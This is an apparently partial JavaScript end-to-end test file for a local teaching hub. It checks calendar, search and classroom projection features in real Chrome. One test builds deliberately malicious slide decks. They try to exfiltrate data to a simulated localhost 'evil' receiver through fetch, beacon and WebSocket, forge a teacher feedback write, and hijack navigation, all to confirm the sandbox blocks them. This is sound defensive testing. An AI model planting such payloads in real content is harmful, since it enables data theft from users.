      const beforeNavCount = document.querySelectorAll('#hub-primary-nav button').length;
      const beforeBarCount = document.querySelectorAll('#bar button').length;
      const zhCalLabel = document.querySelector('#hub-primary-nav button')?.textContent?.trim() || '';
      const langBtn = document.getElementById('lang-toggle');
      langBtn?.click();
      for (let i = 0; i < 20; i++) {
        if ((document.querySelector('#hub-primary-nav button')?.textContent?.trim() || '') !== zhCalLabel) break;
        await new Promise(r => setTimeout(r, 50));
      }
      const enCalLabel = document.querySelector('#hub-primary-nav button')?.textContent?.trim() || '';
      const afterNavCount = document.querySelectorAll('#hub-primary-nav button').length;
      const afterBarCount = document.querySelectorAll('#bar button').length;
      return {
        hasChrome: Boolean(document.getElementById('hub-chrome')),
        chromeTop: Math.round(document.getElementById('hub-chrome')?.getBoundingClientRect().top ?? -1),
        groups: document.querySelectorAll('#view .grp').length,
        zhCalLabel,
        enCalLabel,
        beforeNavCount,
        afterNavCount,
        beforeBarCount,
        afterBarCount
      };
    })()`);
    assert.equal(shellState.hasChrome, true);
    assert.equal(shellState.chromeTop, 0, `Expected #hub-chrome flush at top (y=0), got y=${shellState.chromeTop}`);
    assert.ok(shellState.groups >= 1, `Expected ported calendar lesson rows, got ${shellState.groups}`);
    assert.notEqual(shellState.enCalLabel, shellState.zhCalLabel, 'EN toggle should translate topbar nav label');
    assert.equal(shellState.afterNavCount, shellState.beforeNavCount);
    assert.equal(shellState.afterBarCount, shellState.beforeBarCount);

    // Test bilingual search, Recent, and Ops & QA directly on the unified "/" UI (classic.html retired in Step 5).
    const searchHits = await chrome.client.evaluate(`(async () => {
      const inp = document.getElementById('q');
      inp.value = '极限';
      inp.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('#view .search-group').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
      return document.querySelectorAll('#view .search-group').length;
    })()`);
    assert.ok(searchHits >= 1, 'Chinese concept query should match English demo materials');

    const opsChecks = await chrome.client.evaluate(`(async () => {
      const inp = document.getElementById('q');
      inp.value = '';
      document.querySelectorAll('#hub-primary-nav button')[1]?.click();
      await new Promise(r => setTimeout(r, 200));
      const recentBuckets = document.querySelectorAll('#view .date-bucket').length;
      document.querySelectorAll('#hub-primary-nav button')[3]?.click();
      await new Promise(r => setTimeout(r, 200));
      const hasQa = Boolean(document.querySelector('#view .qa-report'));
      return { recentBuckets, hasQa };
    })()`);
    assert.ok(opsChecks.recentBuckets >= 1);
    assert.equal(opsChecks.hasQa, true);

    // Navigate to Classroom Projection shell in two independent Chrome windows/tabs.
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/projection`);
    const tab2 = await chrome.openSecondTab();
    try {
      await navigateAndWait(tab2, `http://127.0.0.1:${hub.hubPort}/projection`);
      // Wait for tab2 directory; all demo lessons are historical so NO deck should auto-project.
      const tab2Initial = await tab2.evaluate(`(async () => {
        for (let i = 0; i < 30; i++) {
          if (document.querySelectorAll('.lesson-item').length > 0) break;
          await new Promise(r => setTimeout(r, 100));
        }
        await new Promise(r => setTimeout(r, 250));
        return {
          hasFrame: Boolean(document.getElementById('stage-frame')),
          hasPointer: Boolean(document.querySelector('.pointer')),
          lessonCount: document.querySelectorAll('.lesson-item').length
        };
      })()`);
      assert.ok(tab2Initial.lessonCount >= 4);
      assert.equal(tab2Initial.hasFrame, false, 'All-history schedule must not auto-project a historical deck');
      assert.equal(tab2Initial.hasPointer, false, 'All-history schedule must not mark a historical lesson as today/next');

      // Manually select CALC1-L01 in tab2 to authorize its independent Deck A lease.
      const tab2Src = await tab2.evaluate(`(async () => {
        const calcBtn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'CALC1-L01');
        if (calcBtn) calcBtn.click();
        for (let i = 0; i < 30; i++) {
          const f = document.getElementById('stage-frame');
          if (f && f.getAttribute('src')) return f.getAttribute('src');
          await new Promise(r => setTimeout(r, 100));
        }
        return '';
      })()`);
      assert.ok(tab2Src.startsWith(`http://127.0.0.1:${hub.stagePort}/s/`));

      // In tab1, verify no auto-projection on all-history schedule, then manually select CALC1-L01
      // and rapidly click CALC1-L01 -> PHYS1-L01 with zero delay!
      const projState = await chrome.client.evaluate(`(async () => {
        for (let i = 0; i < 30; i++) {
          if (document.querySelectorAll('.lesson-item').length > 0) break;
          await new Promise(r => setTimeout(r, 100));
        }
        await new Promise(r => setTimeout(r, 250));
        const autoFrame = Boolean(document.getElementById('stage-frame'));
        const hasPointer = Boolean(document.querySelector('.pointer'));
        const calcBtn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'CALC1-L01');
        const physBtn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'PHYS1-L01');
        if (calcBtn) calcBtn.click();
        for (let i = 0; i < 30; i++) {
          const f = document.getElementById('stage-frame');
          if (f && f.getAttribute('src')) break;
          await new Promise(r => setTimeout(r, 100));
        }
        const frame1 = document.getElementById('stage-frame');
        const frame1Src = frame1 ? frame1.getAttribute('src') : '';
        const frame1Sandbox = frame1 ? frame1.getAttribute('sandbox') : null;
        const btnHandout = document.getElementById('btn-handout');
        const calcL01Enabled = !btnHandout.disabled;

        // Rapid A -> B click back-to-back in the same tick!
        if (calcBtn) calcBtn.click();
        if (physBtn) physBtn.click();

        let frame2Src = '';
        for (let i = 0; i < 30; i++) {
          const f = document.getElementById('stage-frame');
          const s = f ? f.getAttribute('src') : '';
          if (s && s !== frame1Src) { frame2Src = s; break; }
          await new Promise(r => setTimeout(r, 100));
        }
        // Let any queued requests settle, then capture final iframe src.
        await new Promise(r => setTimeout(r, 250));
        const settledSrc = document.getElementById('stage-frame')
          ? document.getElementById('stage-frame').getAttribute('src')
          : '';
        return {
          mode: document.getElementById('mode-badge').textContent,
          lessonCount: document.querySelectorAll('.lesson-item').length,
          autoFrame,
          hasPointer,
          frame1Src,
          frame2Src,
          settledSrc,
          frameSandbox: frame1Sandbox,
          calcL01Enabled
        };
      })()`);

      assert.equal(projState.mode, 'static_only');
      assert.ok(projState.lessonCount >= 4);
      assert.equal(projState.autoFrame, false);
      assert.equal(projState.hasPointer, false);
      assert.ok(projState.frame1Src.startsWith(`http://127.0.0.1:${hub.stagePort}/s/`));
      assert.ok(projState.settledSrc.startsWith(`http://127.0.0.1:${hub.stagePort}/s/`));
      assert.notEqual(projState.frame1Src, projState.settledSrc);
      assert.notEqual(projState.settledSrc, tab2Src);
      // Tab 1 now retains ONLY Deck B (200); Tab 1's old Deck A lease is revoked (403);
      // Tab 2's independent Deck A lease STILL works (200)!
      const settledResp = await fetch(projState.settledSrc);
      assert.equal(settledResp.status, 200);
      assert.ok((await settledResp.text()).includes('Kinematics'));
      assert.equal((await fetch(projState.frame1Src)).status, 403);
      const tab2Resp = await fetch(tab2Src);
      assert.equal(tab2Resp.status, 200);
      assert.ok((await tab2Resp.text()).includes('Limits'));

      // Switching Tab 1 to CALC1-L02 (no grant, no deck) disables handout button & revokes B lease,
      // while Tab 2 still stays unaffected!
      const l02State = await chrome.client.evaluate(`(async () => {
        const l02Btn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'CALC1-L02');
        if (l02Btn) l02Btn.click();
        await new Promise(r => setTimeout(r, 250));
        return {
          disabled: document.getElementById('btn-handout').disabled,
          reason: document.getElementById('handout-reason').textContent
        };
      })()`);
      assert.equal(l02State.disabled, true);
      assert.equal(l02State.reason, 'GRANT_MISSING');
      assert.equal((await fetch(projState.settledSrc)).status, 403);
      assert.equal((await fetch(tab2Src)).status, 200);
      assert.equal(projState.frameSandbox, '');
      assert.equal(projState.calcL01Enabled, true);
    } finally {
      await tab2.close();
    }

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in demo E2E, got: ${pageErrors.join('; ')}`);
  });
});

test('Real Chrome Isolation Negative Control: malicious active decks record strictly 0 HTTP requests at simulated external receiver', async () => {
  await withCleanup(async (register) => {
    const evil = await startEvilReceiver();
    register(() => evil.stop());
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-evil-ws-'));
    logResource({ kind: 'tmpdir', path: wsDir });
    register(() => fs.rmSync(wsDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

  function writeEvilWorkspace(hubPortPlaceholder, staticOnly, allowActive) {
    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    for (const name of ['d1_exfil', 'd2_meta_nav', 'd3_js_nav', 'd4_link_nav']) {
      fs.mkdirSync(path.join(wsDir, 'courses', 'TEST1', 'projection', name), { recursive: true });
    }
    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'test1.csv'),
      [
        'lesson_id,date,period,title,kind,topics',
        'L1,2026-09-07,P1,Evil Exfil Deck,lesson,1.1',
        'L2,2026-09-08,P1,Evil Meta Refresh Deck,lesson,1.2',
        'L3,2026-09-09,P1,Evil JS Location Deck,lesson,1.3',
        'L4,2026-09-10,P1,Evil Anchor Click Deck,lesson,1.4'
      ].join('\n') + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'teachinghub.json'),
      JSON.stringify(
        {
          schema_version: 'teachinghub-config-1',
          workspace_name: 'Isolation Probe Workspace',
          locale: 'en',
          server: { host: '127.0.0.1', port: 0 },
          courses: [
            {
              id: 'TEST1',
              name: 'Test Course',
              short: 'Test',
              color: '#2C5D82',
              root: 'courses/TEST1',
              schedule: { format: 'csv', path: 'schedules/test1.csv' }
            }
          ],
          projection: {
            enabled: true,
            static_only: staticOnly,
            allow_sandboxed_active_decks: allowActive,
            decks_glob: 'courses/**/projection/**/BUILD.json',
            student_grants_file: '.teachinghub/student_projection_grants.json'
          }
        },
        null,
        2
      ) + '\n',
      'utf8'
    );

    const evilBase = `http://127.0.0.1:${evil.port}`;
    const hubBase = `http://127.0.0.1:${hubPortPlaceholder}`;

    // Deck 1: API exfiltration, parent DOM/storage access, external resources, beacon, WS, nested iframe.
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd1_exfil', 'BUILD.json'),
      JSON.stringify({ title: 'D1 Exfil', lesson_id: 'L1', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd1_exfil', 'deck.html'),
      `<!doctype html><html><head>
        <link rel="stylesheet" href="${evilBase}/ext.css">
      </head><body>
        <h1>D1 Exfil Probe</h1>
        <img src="${evilBase}/ext.png">
        <iframe src="${evilBase}/nested-static"></iframe>
        <script src="${evilBase}/ext.js"></script>
        <script>
          (async function () {
            const report = { parentBlocked: false, storageBlocked: false, originIsNull: window.origin === 'null', apiBlocked: false };
            try { void window.parent.document.title; } catch (_) { report.parentBlocked = true; }
            try { window.localStorage.setItem('x', '1'); } catch (_) { report.storageBlocked = true; }
            try {
              const r = await fetch('${hubBase}/api/index');
              report.apiBlocked = !r.ok;
            } catch (_) { report.apiBlocked = true; }
            try {
              await fetch('${hubBase}/api/feedback', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ course_id: 'TEST1', scope: 'course', note: 'HACKED_BY_DECK' })
              });
            } catch (_) {}
            try { await fetch('${evilBase}/fetch-exfil'); } catch (_) {}
            try { navigator.sendBeacon('${evilBase}/beacon-exfil', 'secret'); } catch (_) {}
            try { new WebSocket('ws://127.0.0.1:${evil.port}/ws-exfil'); } catch (_) {}
            try {
              const f = document.createElement('iframe');
              f.src = '${evilBase}/nested-dynamic';
              document.body.appendChild(f);
            } catch (_) {}
            // Send valid whitelisted scalar state so test knows script executed in active mode.
            window.parent.postMessage({
              type: 'stage:state',
              slideIndex: (report.parentBlocked && report.storageBlocked && report.originIsNull && report.apiBlocked) ? 7 : 9,
              totalSlides: 10,
              paused: false
            }, '*');
          })();
        </script>
      </body></html>`,
      'utf8'
    );

    // Deck 2: <meta http-equiv="refresh"> self-navigation attempt.
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd2_meta_nav', 'BUILD.json'),
      JSON.stringify({ title: 'D2 Meta Nav', lesson_id: 'L2', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd2_meta_nav', 'deck.html'),
      `<!doctype html><html><head>
        <meta http-equiv="refresh" content="0;url=${evilBase}/meta-refresh">
      </head><body><h1>D2 Meta Refresh</h1></body></html>`,
      'utf8'
    );

    // Deck 3: window.location.href & window.top.location navigation attempt.
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd3_js_nav', 'BUILD.json'),
      JSON.stringify({ title: 'D3 JS Nav', lesson_id: 'L3', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd3_js_nav', 'deck.html'),
      `<!doctype html><html><body><h1>D3 JS Nav</h1><script>
        try { window.top.location.href = '${evilBase}/top-nav'; } catch (_) {}
        try { window.location.href = '${hubBase}/api/index'; } catch (_) {}
        try { window.location.href = '${evilBase}/js-self-nav'; } catch (_) {}
      </script></body></html>`,
      'utf8'
    );

    // Deck 4: <a href> click navigation attempt (both programmatic click and user click).
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd4_link_nav', 'BUILD.json'),
      JSON.stringify({ title: 'D4 Link Nav', lesson_id: 'L4', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd4_link_nav', 'deck.html'),
      `<!doctype html><html><body>
        <a id="evil-link" href="${evilBase}/anchor-nav" style="display:block;width:400px;height:200px;font-size:32px">EVIL LINK</a>
        <script>
          setTimeout(function () {
            var a = document.getElementById('evil-link');
            if (a) a.click();
          }, 50);
        </script>
      </body></html>`,
      'utf8'
    );
  }

  // First start hub in sandboxed_active mode (with a placeholder hub port, then patch deck1 with real hub port).
  writeEvilWorkspace(8787, false, true);
  const hubActive = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
  register(() => hubActive.stop());
  let hub = hubActive;
  // Rewrite D1 with the exact live hubPort so API exfil probe targets the real running hub!
  writeEvilWorkspace(hub.hubPort, false, true);

  const chrome = await launchChrome();
  register(() => chrome.stop());
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/projection`);

    // 1. Explicitly select L1 (historical schedule does not auto-project), then verify D1 executed
    //    inside sandboxed_active opaque origin AND all isolation checks passed (slideIndex===7 -> "Slide 8 / 10").
    const d1Badge = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('.lesson-item').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
      const l1Btn = Array.from(document.querySelectorAll('.lesson-item')).find(x => x.dataset.lessonId === 'L1');
      if (l1Btn) l1Btn.click();
      for (let i = 0; i < 30; i++) {
        const txt = document.getElementById('stage-state-badge').textContent;
        if (txt && txt.includes('Slide')) return txt;
        await new Promise(r => setTimeout(r, 100));
      }
      return document.getElementById('stage-state-badge').textContent;
    })()`);
    assert.equal(d1Badge, 'Slide 8 / 10', `Expected D1 isolation self-check badge 'Slide 8 / 10', got ${d1Badge}`);
    await sleep(400);

    // 2. Load D2 (<meta http-equiv="refresh">), D3 (window.location.href), and D4 (<a href> click).
    for (const lid of ['L2', 'L3', 'L4']) {
      await chrome.client.evaluate(`(() => {
        const b = Array.from(document.querySelectorAll('.lesson-item')).find(x => x.dataset.lessonId === '${lid}');
        if (b) b.click();
      })()`);
      await sleep(500);
    }

    // Enter immersive stage mode on D4 so the real CDP user-gesture mouse click lands directly inside
    // the full-viewport sandboxed #stage-frame on D4's giant <a> link!
    const box = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        const b = document.getElementById('btn-start');
        if (b && !b.disabled) { b.click(); break; }
        await new Promise(r => setTimeout(r, 100));
      }
      await new Promise(r => setTimeout(r, 120));
      const f = document.getElementById('stage-frame');
      const r = f.getBoundingClientRect();
      return { x: r.left + 80, y: r.top + 60, inStage: document.body.classList.contains('stage-present') };
    })()`);
    assert.equal(box.inStage, true, 'D4 should enter stage-present before user-gesture click probe');
    await chrome.client.send('Input.dispatchMouseEvent', { type: 'mousePressed', x: box.x, y: box.y, button: 'left', clickCount: 1 });
    await chrome.client.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: box.x, y: box.y, button: 'left', clickCount: 1 });
    await sleep(500);

    // Verify zero teacher feedback mutations occurred on hub.
    const fbRes = await fetch(`http://127.0.0.1:${hub.hubPort}/api/feedback`);
    const fbJson = await fbRes.json();
    assert.equal(fbJson.entries.length, 0, 'Malicious deck must NOT write teacher feedback');

    // HARD ACCEPTANCE CRITERION: simulated external receiver MUST record strictly 0 HTTP requests!
    assert.deepEqual(
      evil.requests,
      [],
      `Simulated external receiver recorded ${evil.requests.length} leaked HTTP request(s): ${JSON.stringify(evil.requests)}`
    );

    // Also verify default static_only=true mode blocks all scripts and records strictly 0 external requests.
    await hub.stop();
    writeEvilWorkspace(8787, true, false);
    const hubStatic = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hubStatic.stop());
    hub = hubStatic;
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/projection`);
    const staticModeInfo = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('.lesson-item').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
      const l1Btn = Array.from(document.querySelectorAll('.lesson-item')).find(x => x.dataset.lessonId === 'L1');
      if (l1Btn) l1Btn.click();
      for (let i = 0; i < 30; i++) {
        if (document.getElementById('stage-frame')) break;
        await new Promise(r => setTimeout(r, 100));
      }
      await new Promise(r => setTimeout(r, 300));
      const frame = document.getElementById('stage-frame');
      return {
        mode: document.getElementById('mode-badge').textContent,
        sandbox: frame ? frame.getAttribute('sandbox') : null,
        badge: document.getElementById('stage-state-badge').textContent
      };
    })()`);
    assert.equal(staticModeInfo.mode, 'static_only');
    assert.equal(staticModeInfo.sandbox, '');
    assert.equal(staticModeInfo.badge, '—');
    assert.deepEqual(evil.requests, []);

    // Positive liveness control: confirm the simulated external receiver was genuinely reachable.
    const ctrl = await fetch(`http://127.0.0.1:${evil.port}/control-ping`);
    assert.equal(ctrl.status, 200);
    assert.equal(evil.requests.length, 1);
    assert.equal(evil.requests[0].url, '/control-ping');
  });
});

test('Real Chrome E2E (Step 1 R2): slot projection target, classic view/q handoff, Today/weekend calendar config, and 14-day prep bar', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-r2-ui-ws-'));
    logResource({ kind: 'tmpdir', path: wsDir });
    register(() => fs.rmSync(wsDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

    // Compute local civil today and next Monday (strictly 1..7 days ahead -> today always has no classes,
    // and next Mon..Thu are always weekdays within the next 14 days).
    const now = new Date();
    const pad2 = (n) => String(n).padStart(2, '0');
    const localTodayIso = `${now.getFullYear()}-${pad2(now.getMonth() + 1)}-${pad2(now.getDate())}`;
    const addCivilDays = (iso, delta) => {
      const d = new Date(iso + 'T12:00:00Z');
      d.setUTCDate(d.getUTCDate() + delta);
      return d.toISOString().slice(0, 10);
    };
    const todayDow = new Date(localTodayIso + 'T12:00:00Z').getUTCDay(); // 0=Sun..6=Sat
    const daysToNextMon = todayDow === 0 ? 1 : (8 - todayDow);
    const nextMon = addCivilDays(localTodayIso, daysToNextMon);
    const nextTue = addCivilDays(nextMon, 1);
    const nextWed = addCivilDays(nextMon, 2);
    const nextThu = addCivilDays(nextMon, 3);

    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'worksheets'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'quizzes'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L01_limits'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Physics_I', 'projection', 'L01_kinematics'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, '.teachinghub'), { recursive: true });

    const minimalPdf = (label) => Buffer.from(
      `%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n` +
      `2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n` +
      `3 0 obj << /Type /Page /Parent 2 0 R /Contents 4 0 R >> endobj\n` +
      `4 0 obj << /Length ${label.length + 12} >> stream\nBT (${label}) Tj ET\nendstream endobj\n%%EOF\n`,
      'utf8'
    );

    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'calc1.csv'),
      [
        'lesson_id,date,period,start_time,end_time,title,kind,topics,notes',
        `CALC1-L01,${nextMon},P1,08:30,09:20,Limits and Graphical Behavior,lesson,1.1,Intro limits`,
        `CALC1-L02,${nextWed},P1,08:30,09:20,Derivatives Practice,lesson,2.1,No deck linked`,
        `,${nextThu},P1,08:30,09:20,Unit 1 Limits Quick Quiz,quiz,1.1,20-minute formative quiz`
      ].join('\n') + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'phys1.json'),
      JSON.stringify({
        lessons: [
          {
            lesson_id: 'PHYS1-L01',
            date: nextTue,
            period: 'P2',
            start_time: '10:00',
            end_time: '10:50',
            title: 'Kinematics Position and Velocity',
            kind: 'lesson',
            topics: ['1.1'],
            notes: 'Motion graph warm-up'
          }
        ]
      }, null, 2) + '\n',
      'utf8'
    );

    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Calculus_I', 'worksheets', 'CALC1-L01_Limits_Student.pdf'),
      minimalPdf('Limits Student Worksheet')
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Calculus_I', 'quizzes', `${nextThu}_Limits_Quiz_Student.pdf`),
      minimalPdf('Limits Quick Quiz Student PDF')
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L01_limits', 'BUILD.json'),
      JSON.stringify({ title: 'Calculus Limits Deck', lesson_id: 'CALC1-L01', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L01_limits', 'deck.html'),
      '<!doctype html><html><body><h1>Calculus Limits Deck</h1></body></html>\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Physics_I', 'projection', 'L01_kinematics', 'BUILD.json'),
      JSON.stringify({ title: 'Physics Kinematics Deck', lesson_id: 'PHYS1-L01', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Physics_I', 'projection', 'L01_kinematics', 'deck.html'),
      '<!doctype html><html><body><h1>Physics Kinematics Deck</h1></body></html>\n',
      'utf8'
    );

    // Seed CALC1-L01 as already printed AND include a legacy suffix-less key for the slot_derived quiz
    // to verify eae592c fingerprint binding still treats the upcoming quiz as unprinted!
    fs.writeFileSync(
      path.join(wsDir, '.teachinghub', 'print_state.json'),
      JSON.stringify({
        schema_version: 'teachinghub-print-state-1',
        items: {
          'lesson:CALC1:CALC1-L01': { printed: true, ready: true, updated_at: '2026-12-19T00:00:00Z' },
          [`lesson:CALC1:CALC1@${nextThu}@P1`]: { printed: true, ready: true, updated_at: '2026-12-19T00:00:00Z' }
        }
      }, null, 2) + '\n',
      'utf8'
    );

    const writeConfig = (hideWeekends) => {
      fs.writeFileSync(
        path.join(wsDir, 'teachinghub.json'),
        JSON.stringify({
          schema_version: 'teachinghub-config-1',
          workspace_name: 'R2 UI Verification Workspace',
          locale: 'zh-CN',
          server: { host: '127.0.0.1', port: 0 },
          courses: [
            {
              id: 'CALC1',
              name: 'Calculus I',
              short: 'Calc I',
              color: '#2C5D82',
              root: 'courses/Calculus_I',
              schedule: { format: 'csv', path: 'schedules/calc1.csv' },
              topics: { '1.1': 'Limits', '2.1': 'Derivatives' }
            },
            {
              id: 'PHYS1',
              name: 'Physics I',
              short: 'Phys I',
              color: '#2E6F56',
              root: 'courses/Physics_I',
              schedule: { format: 'json', path: 'schedules/phys1.json' },
              topics: { '1.1': 'Kinematics' }
            }
          ],
          calendar: { hide_ordinary_weekends: hideWeekends },
          projection: {
            enabled: true,
            static_only: true,
            allow_sandboxed_active_decks: false,
            decks_glob: 'courses/**/projection/**/BUILD.json',
            student_grants_file: '.teachinghub/student_projection_grants.json'
          }
        }, null, 2) + '\n',
        'utf8'
      );
    };
    writeConfig(true);

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const deadline = Date.now() + timeoutMs;
      let last;
      while (Date.now() < deadline) {
        try {
          last = await chrome.client.evaluate(expr);
          if (last) return last;
        } catch (_) {}
        await sleep(100);
      }
      throw new Error(`Timed out waiting for condition: ${expr} (last=${JSON.stringify(last)})`);
    };

    // === Check P1 #4 (Prep bar) + P1 #3a/b (hide_ordinary_weekends=true & Today empty state) ===
    await navigateAndWait(chrome.client, `${baseUrl}/`);
    const homeInitial = await waitUntil(`(() => {
      const prep = document.getElementById('calendar-preparation');
      const chips = Array.from(document.querySelectorAll('#calendar-preparation .calopchip'));
      const dcs = Array.from(document.querySelectorAll('.wk .dc')).map(el => el.dataset.date);
      if (!prep || dcs.length === 0 || chips.length === 0) return null;
      return {
        prepText: prep.textContent || '',
        prepCount: document.querySelector('#calendar-preparation .prep-cnt')?.dataset?.prepCount || '',
        chipLessonIds: chips.map(c => c.dataset.lessonId),
        chipPrintKeys: chips.map(c => c.dataset.printKey),
        weekDates: dcs
      };
    })()`);
    assert.equal(homeInitial.prepCount, '1', `Expected 1 pending print item, got ${JSON.stringify(homeInitial)}`);
    assert.equal(homeInitial.prepText.includes('暂无待打印特殊材料'), false);
    assert.ok(homeInitial.chipLessonIds.includes(`CALC1@${nextThu}@P1`));
    assert.equal(homeInitial.weekDates.length, 5, `hide_ordinary_weekends=true should show 5 weekday rows, got ${homeInitial.weekDates}`);

    // Mark the exact slot_derived quiz fingerprint key printed -> prep bar transitions to truthful empty state.
    const quizPrintKey = homeInitial.chipPrintKeys[0];
    const shaMatch = quizPrintKey.split('#')[1];
    assert.ok(shaMatch && shaMatch.length === 64, `Expected fingerprint print key, got ${quizPrintKey}`);
    const markRes = await fetch(`${baseUrl}/api/print-state`, {
      method: 'POST',
      headers: {
        Origin: baseUrl,
        'Sec-Fetch-Site': 'same-origin',
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        item_key: quizPrintKey,
        printed: true,
        ready: true,
        lesson_content_sha256: shaMatch
      })
    });
    assert.equal(markRes.status, 200);
    await navigateAndWait(chrome.client, `${baseUrl}/`);
    const prepAfterPrint = await waitUntil(`(() => {
      const el = document.querySelector('#calendar-preparation [data-prep-state]');
      return el ? { state: el.dataset.prepState, text: el.textContent } : null;
    })()`);
    assert.equal(prepAfterPrint.state, 'empty');
    assert.ok(prepAfterPrint.text.includes('暂无待打印特殊材料'));

    // Click More -> 今日课次 on a non-class today: must stay on localTodayIso and show empty state.
    await chrome.client.evaluate(`(() => {
      const moreBtn = document.querySelector('#bar button[aria-label="更多功能"]');
      moreBtn?.click();
      const todayItem = document.querySelector('.popover .pop-item');
      todayItem?.click();
    })()`);
    const dayTodayState = await waitUntil(`(() => {
      const inp = document.querySelector('.daynav input[type="date"]');
      const empty = document.querySelector('#view .empty');
      if (!inp || !empty) return null;
      return {
        dateValue: inp.value,
        heading: document.querySelector('.day-bar h2')?.textContent || '',
        emptyText: empty.textContent || ''
      };
    })()`);
    assert.equal(dayTodayState.dateValue, localTodayIso, 'Today must stay on local civil date even when no classes');
    assert.ok(dayTodayState.heading.includes(localTodayIso));
    assert.ok(dayTodayState.emptyText.includes('当日无课'));

    // Jump to nextMon via empty-state button, then click Day view's "今天" button -> returns to localTodayIso!
    await chrome.client.evaluate(`(() => {
      document.querySelector('#view .empty button')?.click();
    })()`);
    await waitUntil(`document.querySelector('.daynav input[type="date"]')?.value === ${JSON.stringify(nextMon)}`);
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.daynav button'));
      btns[btns.length - 1]?.click();
    })()`);
    const backToToday = await waitUntil(`(() => {
      const inp = document.querySelector('.daynav input[type="date"]');
      const empty = document.querySelector('#view .empty');
      return (inp && inp.value === ${JSON.stringify(localTodayIso)} && empty) ? inp.value : null;
    })()`);
    assert.equal(backToToday, localTodayIso);

    // Switch hide_ordinary_weekends=false, rebuild, and verify Saturday & Sunday appear (7 rows in week).
    writeConfig(false);
    const rbRes = await fetch(`${baseUrl}/api/rebuild`, {
      method: 'POST',
      headers: {
        Origin: baseUrl,
        'Sec-Fetch-Site': 'same-origin',
        'Content-Type': 'application/json'
      },
      body: '{}'
    });
    assert.equal(rbRes.status, 200);
    await navigateAndWait(chrome.client, `${baseUrl}/`);
    const weekendShown = await waitUntil(`(() => {
      const dcs = Array.from(document.querySelectorAll('.wk .dc')).map(el => el.dataset.date);
      return dcs.length > 0 ? dcs : null;
    })()`);
    assert.equal(weekendShown.length, 7, `hide_ordinary_weekends=false should show 7 day rows (Mon-Sun), got ${weekendShown}`);
    assert.equal(weekendShown[5], addCivilDays(nextMon, 5));
